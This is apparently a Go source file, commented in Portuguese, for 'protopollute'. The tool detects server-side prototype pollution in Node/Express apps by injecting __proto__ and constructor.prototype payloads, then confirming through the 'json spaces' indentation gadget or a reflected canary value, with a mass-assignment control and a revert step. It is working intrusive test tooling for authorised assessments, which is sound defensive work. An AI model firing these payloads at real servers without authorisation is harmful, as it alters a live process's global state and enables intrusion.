// protopollute — prototype pollution server-side (Node/JS). Prova por GADGET,
// não por adivinhação: injeta via __proto__/constructor.prototype e confirma
// pelo efeito observável — o gadget seguro "json spaces" do Express (muda a
// indentação do JSON de resposta) e/ou reflexão de um canário. Modifica estado
// global do processo; use só em alvo autorizado. Tenta reverter ao final.
package main

import (
	"bytes"
	"context"
	"crypto/rand"
	"crypto/tls"
	"encoding/hex"
	"flag"
	"fmt"
	"io"
	"net/http"
	"os"
	"strings"
	"time"
)

const (
	toolName     = "protopollute"
	agentePadrao = "protopollute"
)

// houveResposta: ao menos uma requisição obteve resposta (distingue "testado e
// limpo" de "alvo inalcançável" no evento end).
var houveResposta bool

type listaFlag []string

func (l *listaFlag) String() string { return strings.Join(*l, ", ") }
func (l *listaFlag) Set(v string) error {
	if v = strings.TrimSpace(v); v != "" {
		*l = append(*l, v)
	}
	return nil
}

type opcoes struct {
	url        string
	metodo     string
	probe      string
	data       string
	headers    listaFlag
	cookie     string
	ua         string
	timeout    time.Duration
	insecure   bool
	reflexaoSo bool
}

func uso() {
	fmt.Fprint(os.Stderr, `protopollute — prototype pollution server-side (prova por gadget)

MÉTODO
  1) baseline: lê a resposta JSON do -probe (ou da -u);
  2) injeta pollution via __proto__ e constructor.prototype:
     - gadget "json spaces" (Express): passa a indentar o JSON de resposta;
     - canário refletido: uma propriedade que, se poluída, volta na resposta;
  3) confirma SÓ pelo efeito: indentação que surgiu, ou canário refletido.
  Ao fim tenta reverter o "json spaces" para 0.

  Modifica estado global do processo-alvo. Rode apenas com autorização.
  -reflexao-so usa só o canário (não toca na formatação).

USO
  protopollute -u https://alvo/api/perfil -m POST -data '{"nome":"x"}'
  protopollute -u https://alvo/api/set -probe https://alvo/api/me -json

OPÇÕES
  -u          endpoint que recebe JSON (ponto de injeção)
  -m          método (padrão POST)
  -data       corpo JSON base mesclado ao payload (padrão {})
  -probe      URL GET para observar o efeito (padrão: a própria -u)
  -reflexao-so  só testa reflexão de canário (sem o gadget json-spaces)
  -H          header extra, repetível
  -cookie     atalho para header Cookie
  -ua         User-Agent (padrão protopollute)
  -timeout    timeout por requisição (padrão 12s)
  -k          não valida certificado TLS
  -json       NDJSON em stdout (ver ../EVENTOS.md)
`)
}

func main() {
	var o opcoes
	flag.Usage = uso
	flag.StringVar(&o.url, "u", "", "endpoint de injeção")
	flag.StringVar(&o.metodo, "m", "POST", "método HTTP")
	flag.StringVar(&o.data, "data", "{}", "corpo JSON base")
	flag.StringVar(&o.probe, "probe", "", "URL GET para observar o efeito")
	flag.BoolVar(&o.reflexaoSo, "reflexao-so", false, "só reflexão de canário")
	flag.Var(&o.headers, "H", "header extra (repetível)")
	flag.StringVar(&o.cookie, "cookie", "", "atalho para header Cookie")
	flag.StringVar(&o.ua, "ua", agentePadrao, "User-Agent")
	flag.DurationVar(&o.timeout, "timeout", 12*time.Second, "timeout por requisição")
	flag.BoolVar(&o.insecure, "k", false, "não validar certificado TLS")
	jsonFlag := flag.Bool("json", false, "saída NDJSON")
	flag.Parse()
	setupJSON(*jsonFlag)

	if strings.TrimSpace(o.url) == "" {
		uso()
		os.Exit(2)
	}
	if o.probe == "" {
		o.probe = o.url
	}
	if strings.TrimSpace(o.data) == "" {
		o.data = "{}"
	}

	inicio := time.Now()
	emit("begin", evt{"v": 1, "argv": os.Args[1:], "start": inicio.UTC().Format(time.RFC3339), "target": o.url})
	cli := novoCliente(&o)
	achou := false

	// --- 1) Reflexão de canário (seguro) ---
	if r := testaReflexao(cli, &o); r {
		achou = true
	}

	// --- 2) Gadget json-spaces (intrusivo, com reversão) ---
	if !o.reflexaoSo {
		if g := testaJSONSpaces(cli, &o); g {
			achou = true
		}
	}

	if !achou && houveResposta {
		msg("sem evidência de prototype pollution por gadget")
	}
	fim := evt{"ok": houveResposta, "count": jsonCount(), "dur_ms": time.Since(inicio).Milliseconds()}
	if !houveResposta {
		fim["err"] = "nenhuma resposta do alvo (inalcançável?)"
	}
	emit("end", fim)
	flushJSON()
	if !achou {
		os.Exit(1)
	}
}

func testaReflexao(cli *http.Client, o *opcoes) bool {
	prop := "pp" + token(3)
	val := "poll" + token(4)
	// Controle negativo: injeta uma chave PLANA (fora de __proto__/prototype). Se
	// ela também voltar na resposta, o endpoint apenas ecoa/persiste o input
	// (mass-assignment) — então reflexão NÃO distingue prototype pollution e esse
	// sinal é descartado (resta o gadget json-spaces).
	ctrlProp := "ctl" + token(3)
	ctrlVal := "ctl" + token(4)
	if _, _, err := enviar(cli, o.metodo, o.url, mesclar(o.data, fmt.Sprintf(`"%s":"%s"`, ctrlProp, ctrlVal)), o); err == nil {
		if _, body, err := enviar(cli, http.MethodGet, o.probe, "", o); err == nil && bytes.Contains(body, []byte(ctrlVal)) {
			msg("controle: chave plana refletida — o alvo ecoa/persiste input (mass-assignment); reflexão não prova pollution. Pulando teste de reflexão.")
			return false
		}
	}
	base := mesclar(o.data, "")
	for _, carrier := range carriers(fmt.Sprintf(`"%s":"%s"`, prop, val)) {
		corpo := mesclar(base, carrier)
		if _, _, err := enviar(cli, o.metodo, o.url, corpo, o); err != nil {
			msg("injeção falhou: " + err.Error())
			continue
		}
		_, body, err := enviar(cli, http.MethodGet, o.probe, "", o)
		if err != nil {
			continue
		}
		if bytes.Contains(body, []byte(val)) {
			emit("finding", evt{
				"ftype": "prototype-pollution", "sev": "high", "title": "Prototype pollution (canário refletido)",
				"url":    o.url,
				"detail": fmt.Sprintf("após injetar %q via %s, o valor canário %q voltou na resposta de %s — propriedade poluída em Object.prototype refletida em objeto não relacionado.", prop, carrier, val, o.probe),
			})
			if !jsonOut {
				fmt.Printf("[HIGH] prototype pollution: canário %q refletido em %s\n", val, o.probe)
			}
			return true
		}
	}
	return false
}

func testaJSONSpaces(cli *http.Client, o *opcoes) bool {
	// baseline
	_, antes, err := enviar(cli, http.MethodGet, o.probe, "", o)
	if err != nil {
		msg("baseline falhou: " + err.Error())
		return false
	}
	if !pareceJSON(antes) {
		msg("probe não devolve JSON; gadget json-spaces não se aplica (tente -probe num endpoint JSON)")
		return false
	}
	indAntes := indentacao(antes)

	const nsp = 7 // ímpar, improvável de ser o padrão
	defer reverter(cli, o)
	for _, carrier := range carriers(fmt.Sprintf(`"json spaces":%d`, nsp)) {
		corpo := mesclar(o.data, carrier)
		if _, _, err := enviar(cli, o.metodo, o.url, corpo, o); err != nil {
			continue
		}
		_, depois, err := enviar(cli, http.MethodGet, o.probe, "", o)
		if err != nil || !pareceJSON(depois) {
			continue
		}
		indDepois := indentacao(depois)
		if indDepois == nsp && indDepois != indAntes {
			emit("finding", evt{
				"ftype": "prototype-pollution", "sev": "high", "title": "Prototype pollution (gadget json-spaces)",
				"url":    o.url,
				"detail": fmt.Sprintf("injeção de \"json spaces\"=%d via %s mudou a indentação do JSON de %s de %d para %d espaços — confirma pollution de Object.prototype em app Express.", nsp, carrier, o.probe, indAntes, indDepois),
				"cmds":   []string{`payload: {"__proto__":{"json spaces":7}}`},
			})
			if !jsonOut {
				fmt.Printf("[HIGH] prototype pollution: json-spaces %d→%d em %s\n", indAntes, indDepois, o.probe)
			}
			return true
		}
	}
	return false
}

func reverter(cli *http.Client, o *opcoes) {
	for _, carrier := range carriers(`"json spaces":0`) {
		enviar(cli, o.metodo, o.url, mesclar(o.data, carrier), o)
	}
	msg("tentativa de reversão de \"json spaces\" enviada")
}

// carriers embrulha um fragmento "chave":valor nos dois caminhos de pollution
func carriers(frag string) []string {
	return []string{
		fmt.Sprintf(`{"__proto__":{%s}}`, frag),
		fmt.Sprintf(`{"constructor":{"prototype":{%s}}}`, frag),
	}
}

// mesclar junta o objeto base com o payload (concatenação de chaves de 1º nível,
// suficiente para o caso de injeção em merge recursivo).
func mesclar(base, add string) string {
	b := strings.TrimSpace(base)
	if b == "" || b == "{}" {
		if add == "" {
			return "{}"
		}
		return add
	}
	if add == "" {
		return b
	}
	bi := strings.TrimSpace(strings.TrimSuffix(strings.TrimPrefix(b, "{"), "}"))
	ai := strings.TrimSpace(strings.TrimSuffix(strings.TrimPrefix(strings.TrimSpace(add), "{"), "}"))
	if bi == "" {
		return "{" + ai + "}"
	}
	return "{" + bi + "," + ai + "}"
}

func pareceJSON(b []byte) bool {
	t := bytes.TrimSpace(b)
	return len(t) > 0 && (t[0] == '{' || t[0] == '[')
}

// indentacao devolve a largura da indentação do primeiro nível de um JSON
// pretty-printed (0 se compacto/numa linha só).
func indentacao(b []byte) int {
	// Remove espaço/quebras iniciais para que a 1ª quebra encontrada seja a que
	// precede a primeira propriedade indentada (e não uma quebra antes do '{').
	s := strings.TrimLeft(string(b), " \t\r\n")
	i := strings.IndexByte(s, '\n')
	if i < 0 {
		return 0
	}
	n := 0
	for j := i + 1; j < len(s); j++ {
		if s[j] == ' ' {
			n++
		} else {
			break
		}
	}
	return n
}

func enviar(cli *http.Client, metodo, url, corpo string, o *opcoes) (int, []byte, error) {
	ctx, cancel := context.WithTimeout(context.Background(), o.timeout)
	defer cancel()
	var body io.Reader
	if corpo != "" {
		body = strings.NewReader(corpo)
	}
	req, err := http.NewRequestWithContext(ctx, strings.ToUpper(metodo), url, body)
	if err != nil {
		return 0, nil, err
	}
	req.Header.Set("User-Agent", o.ua)
	if corpo != "" {
		req.Header.Set("Content-Type", "application/json")
	}
	if o.cookie != "" {
		req.Header.Set("Cookie", o.cookie)
	}
	for _, h := range o.headers {
		if i := strings.IndexByte(h, ':'); i > 0 {
			req.Header.Set(strings.TrimSpace(h[:i]), strings.TrimSpace(h[i+1:]))
		}
	}
	resp, err := cli.Do(req)
	if err != nil {
		return 0, nil, err
	}
	defer resp.Body.Close()
	houveResposta = true
	bb, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
	emit("http", evt{"url": url, "status": resp.StatusCode, "method": strings.ToUpper(metodo)})
	return resp.StatusCode, bb, nil
}

func novoCliente(o *opcoes) *http.Client {
	tr := &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: o.insecure}, Proxy: http.ProxyFromEnvironment}
	return &http.Client{Transport: tr, Timeout: o.timeout}
}

func token(nbytes int) string {
	b := make([]byte, nbytes)
	if _, err := rand.Read(b); err != nil {
		return "fallbk"
	}
	return hex.EncodeToString(b)
}

func msg(s string) {
	if jsonOut {
		emit("log", evt{"msg": s})
	} else {
		fmt.Fprintln(os.Stderr, s)
	}
}
